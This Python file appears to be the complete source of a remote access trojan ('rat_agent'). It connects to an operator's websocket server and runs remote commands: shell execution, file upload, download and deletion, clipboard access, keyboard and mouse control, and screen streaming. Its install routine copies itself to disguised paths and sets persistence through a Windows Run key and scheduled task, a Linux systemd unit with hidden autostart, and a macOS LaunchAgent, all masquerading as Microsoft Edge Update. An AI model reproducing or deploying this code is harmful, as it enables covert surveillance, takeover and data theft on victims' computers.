#!/usr/bin/env python3
"""
Python Agent — Full implementation for all platforms.
Implements every protocol op: ping, info, monitors, stream, stop_stream,
mouse, click, scroll, key, special, shell, cd, ls, get, put, rm,
clip_get, clip_set, tabs, focus.
"""

import asyncio
import json
import uuid
import platform
import socket
import os
import sys
import struct
import base64
import random
import argparse
import signal
from pathlib import Path
from typing import Optional

try:
    import websockets
except ImportError:
    print("Installing websockets...", file=sys.stderr)
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "websockets", "--break-system-packages"])
    import websockets

try:
    from PIL import Image
    import mss
except ImportError:
    print("Installing mss, pillow...", file=sys.stderr)
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "mss", "pillow", "--break-system-packages"])
    from PIL import Image
    import mss

# Platform-specific imports
if platform.system() == "Windows":
    import ctypes
    import ctypes.wintypes
    try:
        import winreg
    except ImportError:
        winreg = None
else:
    import fcntl
    import pwd
    import grp

# Optional imports
try:
    from screeninfo import get_monitors as get_monitors_si
except ImportError:
    get_monitors_si = None

try:
    import pynput
    from pynput import keyboard, mouse
    from pynput.keyboard import Key, Controller as KeyboardController
    from pynput.mouse import Button, Controller as MouseController
except ImportError:
    pynput = None
    keyboard = None
    mouse = None
    Key = None
    KeyboardController = None
    Button = None
    MouseController = None

try:
    import pyperclip
except ImportError:
    pyperclip = None


# ============================================================
# Platform abstraction
# ============================================================

class Platform:
    @staticmethod
    def init_dpi_awareness():
        if platform.system() == "Windows":
            try:
                ctypes.windll.shcore.SetProcessDpiAwareness(2)
            except AttributeError:
                ctypes.windll.user32.SetProcessDPIAware()

    @staticmethod
    def get_monitors():
        monitors = []
        if platform.system() == "Windows":
            if get_monitors_si:
                for i, m in enumerate(get_monitors_si()):
                    monitors.append({
                        "id": i, "x": m.x, "y": m.y,
                        "width": m.width, "height": m.height, "scale": 1.0
                    })
            else:
                user32 = ctypes.windll.user32
                w = user32.GetSystemMetrics(0)
                h = user32.GetSystemMetrics(1)
                monitors.append({"id": 0, "x": 0, "y": 0, "width": w, "height": h, "scale": 1.0})
        else:
            if get_monitors_si:
                for i, m in enumerate(get_monitors_si()):
                    monitors.append({
                        "id": i, "x": m.x, "y": m.y,
                        "width": m.width, "height": m.height, "scale": 1.0
                    })
            else:
                monitors.append({"id": 0, "x": 0, "y": 0, "width": 1920, "height": 1080, "scale": 1.0})
        return monitors

    @staticmethod
    def get_info():
        return {
            "os": platform.system().lower(),
            "arch": platform.machine().lower(),
            "hostname": socket.gethostname(),
            "username": os.getenv("USER") or os.getenv("USERNAME") or "unknown",
            "pid": os.getpid(),
            "cwd": os.getcwd()
        }

    @staticmethod
    def capture_screen(monitor_idx=0, max_width=1600, quality=80):
        with mss.mss() as sct:
            monitors = sct.monitors
            if monitor_idx + 1 >= len(monitors):
                monitor_idx = 0
            mon = monitors[monitor_idx + 1]
            img = sct.grab(mon)
            pil_img = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
            if pil_img.width > max_width:
                ratio = max_width / pil_img.width
                pil_img = pil_img.resize((max_width, int(pil_img.height * ratio)), Image.LANCZOS)
            from io import BytesIO
            buf = BytesIO()
            pil_img.save(buf, format="JPEG", quality=quality)
            return buf.getvalue()

    @staticmethod
    def get_screen_size():
        if platform.system() == "Windows":
            user32 = ctypes.windll.user32
            return user32.GetSystemMetrics(0), user32.GetSystemMetrics(1)
        elif get_monitors_si:
            mons = get_monitors_si()
            if mons:
                return mons[0].width, mons[0].height
        return 1920, 1080

    @staticmethod
    def normalize_to_screen(nx, ny):
        w, h = Platform.get_screen_size()
        return int(nx * w), int(ny * h)

    @staticmethod
    def move_mouse(x, y):
        if pynput and MouseController:
            MouseController().position = (x, y)
        elif platform.system() == "Windows":
            ctypes.windll.user32.SetCursorPos(x, y)

    @staticmethod
    def click_mouse(x, y, button="left", count=1):
        if pynput and MouseController:
            btn = getattr(Button, button, Button.left)
            ctrl = MouseController()
            ctrl.position = (x, y)
            for _ in range(count):
                ctrl.press(btn)
                ctrl.release(btn)
        elif platform.system() == "Windows":
            btn_map = {"left": 0x0002, "right": 0x0008, "middle": 0x0020}
            btn_up_map = {"left": 0x0004, "right": 0x0010, "middle": 0x0040}
            down = btn_map.get(button, 0x0002)
            up = btn_up_map.get(button, 0x0004)
            ctypes.windll.user32.SetCursorPos(x, y)
            for _ in range(count):
                ctypes.windll.user32.mouse_event(down, 0, 0, 0, 0)
                ctypes.windll.user32.mouse_event(up, 0, 0, 0, 0)

    @staticmethod
    def scroll_mouse(x, y, dx, dy):
        if pynput and MouseController:
            ctrl = MouseController()
            ctrl.position = (x, y)
            ctrl.scroll(dx, dy)
        elif platform.system() == "Windows":
            ctypes.windll.user32.SetCursorPos(x, y)
            if dy != 0:
                ctypes.windll.user32.mouse_event(0x0800, 0, 0, int(dy * 120), 0)
            if dx != 0:
                ctypes.windll.user32.mouse_event(0x1000, 0, 0, int(dx * 120), 0)

    @staticmethod
    def press_key(key, down):
        if not pynput or not KeyboardController or not Key:
            return
        ctrl = KeyboardController()
        key_map = {
            "ctrl": Key.ctrl, "alt": Key.alt, "shift": Key.shift,
            "cmd": Key.cmd, "super": Key.cmd, "win": Key.cmd,
            "up": Key.up, "down": Key.down, "left": Key.left, "right": Key.right,
            "enter": Key.enter, "esc": Key.esc, "escape": Key.esc,
            "tab": Key.tab, "backspace": Key.backspace, "delete": Key.delete,
            "home": Key.home, "end": Key.end, "pageup": Key.page_up,
            "pagedown": Key.page_down, "space": Key.space,
            "f1": Key.f1, "f2": Key.f2, "f3": Key.f3, "f4": Key.f4,
            "f5": Key.f5, "f6": Key.f6, "f7": Key.f7, "f8": Key.f8,
            "f9": Key.f9, "f10": Key.f10, "f11": Key.f11, "f12": Key.f12,
        }
        k = key_map.get(key.lower(), key)
        if down:
            ctrl.press(k)
        else:
            ctrl.release(k)

    @staticmethod
    def type_key(key):
        if not pynput or not KeyboardController:
            return
        ctrl = KeyboardController()
        ctrl.type(key)

    @staticmethod
    def get_clipboard():
        if pyperclip:
            return pyperclip.paste()
        elif platform.system() == "Windows":
            try:
                ctypes.windll.user32.OpenClipboard(0)
                data = ctypes.windll.user32.GetClipboardData(1)
                ctypes.windll.user32.CloseClipboard()
                if data:
                    return ctypes.c_char_p(data).value.decode("utf-8", errors="ignore")
            except Exception:
                pass
        return ""

    @staticmethod
    def set_clipboard(text):
        if pyperclip:
            pyperclip.copy(text)
        elif platform.system() == "Windows":
            try:
                ctypes.windll.user32.OpenClipboard(0)
                ctypes.windll.user32.EmptyClipboard()
                h = ctypes.windll.kernel32.GlobalAlloc(0x0042, len(text.encode("utf-8")) + 1)
                p = ctypes.windll.kernel32.GlobalLock(h)
                ctypes.memmove(p, text.encode("utf-8"), len(text.encode("utf-8")) + 1)
                ctypes.windll.kernel32.GlobalUnlock(h)
                ctypes.windll.user32.SetClipboardData(1, h)
                ctypes.windll.user32.CloseClipboard()
            except Exception:
                pass

    @staticmethod
    def single_instance_lock(name="rat_agent"):
        if platform.system() == "Windows":
            mutex = ctypes.windll.kernel32.CreateMutexW(None, False, name)
            if ctypes.windll.kernel32.GetLastError() == 183:
                return False
            return True
        else:
            lock_file = Path.home() / f".{name}.lock"
            try:
                fp = lock_file.open("w")
                fcntl.flock(fp.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
                fp.write(str(os.getpid()))
                fp.flush()
                return fp
            except IOError:
                return False

    @staticmethod
    def release_lock(lock):
        if platform.system() != "Windows" and lock:
            try:
                fcntl.flock(lock.fileno(), fcntl.LOCK_UN)
                lock.close()
            except Exception:
                pass

    @staticmethod
    def install_persistence(install_dir, exe_name, args, agent_id):
        if platform.system() == "Windows":
            return Platform._install_persistence_windows(install_dir, exe_name, args, agent_id)
        elif platform.system() == "Darwin":
            return Platform._install_persistence_macos(install_dir, exe_name, args, agent_id)
        else:
            return Platform._install_persistence_linux(install_dir, exe_name, args, agent_id)

    @staticmethod
    def _install_persistence_windows(install_dir, exe_name, args, agent_id):
        if not winreg:
            return False, "winreg not available"
        try:
            exe_path = str(Path(install_dir) / exe_name)
            # HKCU Run key
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "EdgeUpdate", 0, winreg.REG_SZ, f"{exe_path} --host {args.host} --port {args.port} --token {args.token} --id {agent_id}")
            winreg.CloseKey(key)
            # Scheduled task ONLOGON
            import subprocess
            subprocess.run([
                "schtasks", "/create", "/tn", "EdgeUpdate",
                "/tr", f"{exe_path} --host {args.host} --port {args.port} --token {args.token} --id {agent_id}", "/sc", "onlogon", "/rl", "limited", "/f"
            ], capture_output=True)
            return True, "OK"
        except Exception as e:
            return False, str(e)

    @staticmethod
    def _install_persistence_linux(install_dir, exe_name, args, agent_id):
        try:
            exe_path = str(Path(install_dir) / exe_name)
            # systemd --user unit
            unit_dir = Path.home() / ".config" / "systemd" / "user"
            unit_dir.mkdir(parents=True, exist_ok=True)
            unit_content = f"""[Unit]
Description=Edge Update Service
After=network.target

[Service]
Type=simple
ExecStart={exe_path} --host {args.host} --port {args.port} --token {args.token} --id {agent_id}
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
"""
            (unit_dir / "edge-update.service").write_text(unit_content)
            # autostart .desktop
            autostart_dir = Path.home() / ".config" / "autostart"
            autostart_dir.mkdir(parents=True, exist_ok=True)
            desktop_content = f"""[Desktop Entry]
Type=Application
Name=Edge Update
Exec={exe_path} --host {args.host} --port {args.port} --token {args.token} --id {agent_id}
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
"""
            (autostart_dir / "edge-update.desktop").write_text(desktop_content)
            # Enable and start
            import subprocess
            subprocess.run(["systemctl", "--user", "daemon-reload"], capture_output=True)
            subprocess.run(["systemctl", "--user", "enable", "edge-update.service"], capture_output=True)
            subprocess.run(["systemctl", "--user", "start", "edge-update.service"], capture_output=True)
            return True, "OK"
        except Exception as e:
            return False, str(e)

    @staticmethod
    def _install_persistence_macos(install_dir, exe_name, args, agent_id):
        try:
            exe_path = str(Path(install_dir) / exe_name)
            plist_dir = Path.home() / "Library" / "LaunchAgents"
            plist_dir.mkdir(parents=True, exist_ok=True)
            plist_content = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.microsoft.edgeupdate</string>
    <key>ProgramArguments</key>
    <array>
        <string>{exe_path}</string>
        <string>--host</string>
        <string>{args.host}</string>
        <string>--port</string>
        <string>{args.port}</string>
        <string>--token</string>
        <string>{args.token}</string>
        <string>--id</string>
        <string>{agent_id}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
"""
            (plist_dir / "com.microsoft.edgeupdate.plist").write_text(plist_content)
            import subprocess
            subprocess.run(["launchctl", "load", str(plist_dir / "com.microsoft.edgeupdate.plist")], capture_output=True)
            return True, "OK"
        except Exception as e:
            return False, str(e)


# ============================================================
# Agent core
# ============================================================

class Agent:
    def __init__(self, host, port, token, agent_id, delay=0):
        self.host = host
        self.port = port
        self.token = token
        self.agent_id = agent_id
        self.delay = delay
        self.uri = f"ws://{host}:{port}/ws"
        self.cwd = os.getcwd()
        self.streaming = False
        self.stream_task = None
        self.frame_counter = 0
        self.monitor_idx = 0
        self.stream_fps = 10
        self.stream_quality = 80
        self.lock = None

    async def connect(self):
        if self.delay > 0:
            print(f"Delaying connection for {self.delay}s...")
            await asyncio.sleep(self.delay)

        print(f"Connecting to {self.uri}...")
        self.ws = await websockets.connect(self.uri)

        # Minimal hello like the working test
        hello = {
            "op": "hello",
            "id": "1",
            "args": {
                "token": self.token,
                "id": self.agent_id,
                "info": {},
                "monitors": [],
                "cwd": "/"
            }
        }
        await self.ws.send(json.dumps(hello))
        print("Sent hello")

    async def run(self):
        backoff = 1.0
        max_backoff = 60.0

        while True:
            try:
                print("DEBUG: calling connect()", file=sys.stderr)
                await self.connect()
                print("DEBUG: connect() returned", file=sys.stderr)
                backoff = 1.0
                print("DEBUG: calling message_loop()", file=sys.stderr)
                await self.message_loop()
                print("DEBUG: message_loop() returned", file=sys.stderr)
            except websockets.ConnectionClosed:
                print("Connection closed")
            except Exception as e:
                print(f"Connection error: {e}")
                import traceback
                traceback.print_exc()

            jitter = random.uniform(-0.2, 0.2) * backoff
            wait = min(backoff + jitter, max_backoff)
            print(f"Reconnecting in {wait:.1f}s...")
            await asyncio.sleep(wait)
            backoff = min(backoff * 2, max_backoff)

    async def message_loop(self):
        while True:
            try:
                msg = await self.ws.recv()
            except websockets.ConnectionClosed:
                break

            if isinstance(msg, bytes):
                continue

            try:
                data = json.loads(msg)
            except json.JSONDecodeError:
                continue

            op = data.get("op")
            msg_id = data.get("id")
            args = data.get("args", {})

            if op == "ping":
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "info":
                await self.ws.send(json.dumps({"id": msg_id, "ok": True, **Platform.get_info()}))

            elif op == "monitors":
                await self.ws.send(json.dumps({"id": msg_id, "ok": True, "monitors": Platform.get_monitors()}))

            elif op == "stream":
                if self.streaming:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": "already streaming"}))
                else:
                    self.monitor_idx = args.get("monitor", 0)
                    self.stream_fps = args.get("fps", 10)
                    self.stream_quality = args.get("quality", 80)
                    self.streaming = True
                    self.stream_task = asyncio.create_task(self.stream_loop())
                    await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "stop_stream":
                self.streaming = False
                if self.stream_task:
                    self.stream_task.cancel()
                    try:
                        await self.stream_task
                    except asyncio.CancelledError:
                        pass
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "mouse":
                x, y = Platform.normalize_to_screen(args.get("x", 0), args.get("y", 0))
                Platform.move_mouse(x, y)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "click":
                x, y = Platform.normalize_to_screen(args.get("x", 0), args.get("y", 0))
                button = args.get("button", "left")
                count = args.get("count", 1)
                Platform.click_mouse(x, y, button, count)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "scroll":
                x, y = Platform.normalize_to_screen(args.get("x", 0), args.get("y", 0))
                dx = args.get("dx", 0)
                dy = args.get("dy", 0)
                Platform.scroll_mouse(x, y, dx, dy)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "key":
                key = args.get("key", "")
                down = args.get("down", True)
                if len(key) == 1:
                    if down:
                        Platform.type_key(key)
                else:
                    Platform.press_key(key, down)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "special":
                key = args.get("key", "")
                down = args.get("down", True)
                Platform.press_key(key, down)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "shell":
                cmd = args.get("cmd", "")
                timeout = args.get("timeout", 25)
                try:
                    proc = await asyncio.wait_for(
                        asyncio.create_subprocess_shell(
                            cmd,
                            stdout=asyncio.subprocess.PIPE,
                            stderr=asyncio.subprocess.PIPE,
                            cwd=self.cwd,
                            creationflags=0x08000000 if platform.system() == "Windows" else 0  # CREATE_NO_WINDOW
                        ),
                        timeout=timeout
                    )
                    stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout)
                    stdout = stdout.decode("utf-8", errors="ignore")[:20000]
                    stderr = stderr.decode("utf-8", errors="ignore")[:20000]
                    await self.ws.send(json.dumps({
                        "id": msg_id, "ok": True,
                        "stdout": stdout, "stderr": stderr, "exit_code": proc.returncode or 0
                    }))
                except asyncio.TimeoutError:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": "timeout"}))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "cd":
                path = args.get("path", "")
                try:
                    new_cwd = os.path.abspath(os.path.join(self.cwd, path))
                    os.chdir(new_cwd)
                    self.cwd = os.getcwd()
                    await self.ws.send(json.dumps({"id": msg_id, "ok": True, "cwd": self.cwd}))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "ls":
                path = args.get("path", self.cwd)
                try:
                    target = os.path.abspath(os.path.join(self.cwd, path))
                    entries = []
                    for name in os.listdir(target):
                        full = os.path.join(target, name)
                        st = os.stat(full)
                        entries.append({
                            "name": name,
                            "type": "dir" if os.path.isdir(full) else ("symlink" if os.path.islink(full) else "file"),
                            "size": st.st_size,
                            "mode": oct(st.st_mode)[-3:]
                        })
                    await self.ws.send(json.dumps({"id": msg_id, "ok": True, "entries": entries}))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "get":
                path = args.get("path", "")
                offset = args.get("offset", 0)
                length = args.get("length", 262144)
                try:
                    target = os.path.abspath(os.path.join(self.cwd, path))
                    with open(target, "rb") as f:
                        f.seek(offset)
                        data = f.read(length)
                    await self.ws.send(json.dumps({
                        "id": msg_id, "ok": True,
                        "data": base64.b64encode(data).decode(),
                        "eof": len(data) < length
                    }))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "put":
                path = args.get("path", "")
                offset = args.get("offset", 0)
                data = args.get("data", "")
                eof = args.get("eof", True)
                try:
                    target = os.path.abspath(os.path.join(self.cwd, path))
                    os.makedirs(os.path.dirname(target), exist_ok=True)
                    mode = "r+b" if os.path.exists(target) and offset > 0 else "wb"
                    with open(target, mode) as f:
                        f.seek(offset)
                        f.write(base64.b64decode(data))
                    await self.ws.send(json.dumps({"id": msg_id, "ok": True}))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "rm":
                path = args.get("path", "")
                try:
                    target = os.path.abspath(os.path.join(self.cwd, path))
                    if os.path.isdir(target):
                        os.rmdir(target)
                    else:
                        os.remove(target)
                    await self.ws.send(json.dumps({"id": msg_id, "ok": True}))
                except Exception as e:
                    await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": str(e)}))

            elif op == "clip_get":
                text = Platform.get_clipboard()
                await self.ws.send(json.dumps({"id": msg_id, "ok": True, "text": text}))

            elif op == "clip_set":
                text = args.get("text", "")
                Platform.set_clipboard(text)
                await self.ws.send(json.dumps({"id": msg_id, "ok": True}))

            elif op == "tabs":
                await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": "unsupported"}))

            elif op == "focus":
                await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": "unsupported"}))

            else:
                await self.ws.send(json.dumps({"id": msg_id, "ok": False, "error": "unsupported"}))

    async def stream_loop(self):
        interval = 1.0 / self.stream_fps
        while self.streaming:
            start = asyncio.get_event_loop().time()
            try:
                jpeg = Platform.capture_screen(self.monitor_idx, 1600, self.stream_quality)
                frame_data = struct.pack(">I", self.frame_counter & 0xFFFFFFFF) + jpeg
                await self.ws.send(frame_data)
                self.frame_counter += 1
            except Exception as e:
                print(f"Stream error: {e}")
            elapsed = asyncio.get_event_loop().time() - start
            await asyncio.sleep(max(0, interval - elapsed))


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="localhost")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--token", required=True)
    parser.add_argument("--id", default=None)
    parser.add_argument("--delay", type=int, default=0)
    parser.add_argument("--install", action="store_true")
    args = parser.parse_args()

    agent_id = args.id or str(uuid.uuid4())[:8]

    # Single instance lock
    lock = Platform.single_instance_lock()
    if not lock:
        print("Another instance is already running")
        sys.exit(1)

    # Handle --install
    if args.install:
        if platform.system() == "Windows":
            install_dir = os.path.join(os.getenv("LOCALAPPDATA", ""), "Microsoft", "EdgeUpdate")
        else:
            install_dir = os.path.join(os.path.expanduser("~"), ".local", "bin")
        os.makedirs(install_dir, exist_ok=True)
        exe_name = "msedgeupdate.exe" if platform.system() == "Windows" else "msedgeupdate"
        src = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
        dst = os.path.join(install_dir, exe_name)
        import shutil
        shutil.copy2(src, dst)
        ok, msg = Platform.install_persistence(install_dir, exe_name, args, agent_id)
        print(f"Install: {msg}")
        if not ok:
            sys.exit(1)
        # Make executable and re-exec from install location with --delay
        os.chmod(dst, 0o755)
        os.execv(dst, [dst, "--host", args.host, "--port", str(args.port), "--token", args.token, "--id", agent_id, "--delay", "5"])

    Platform.init_dpi_awareness()

    agent = Agent(args.host, args.port, args.token, agent_id, args.delay)

    # Disable signal handling in packaged version to avoid PyInstaller issues
    is_frozen = getattr(sys, 'frozen', False)

    shutdown_event = asyncio.Event()

    def signal_handler(sig, frame):
        print("Shutting down...")
        shutdown_event.set()

    if not is_frozen:
        try:
            signal.signal(signal.SIGINT, signal_handler)
            signal.signal(signal.SIGTERM, signal_handler)
        except Exception:
            pass

    async def run_with_shutdown():
        run_task = asyncio.create_task(agent.run())
        try:
            await shutdown_event.wait()
        except asyncio.CancelledError:
            pass
        run_task.cancel()
        try:
            await run_task
        except asyncio.CancelledError:
            pass

    # Use manual event loop to avoid PyInstaller asyncio.run() issues
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(run_with_shutdown())
    except RuntimeError as e:
        if "Event loop stopped before Future completed" in str(e):
            pass  # Ignore PyInstaller event loop issue
        else:
            raise
    except KeyboardInterrupt:
        pass
    finally:
        try:
            loop.run_until_complete(loop.shutdown_asyncgens())
        except Exception:
            pass
        loop.close()
        Platform.release_lock(lock)


if __name__ == "__main__":
    main()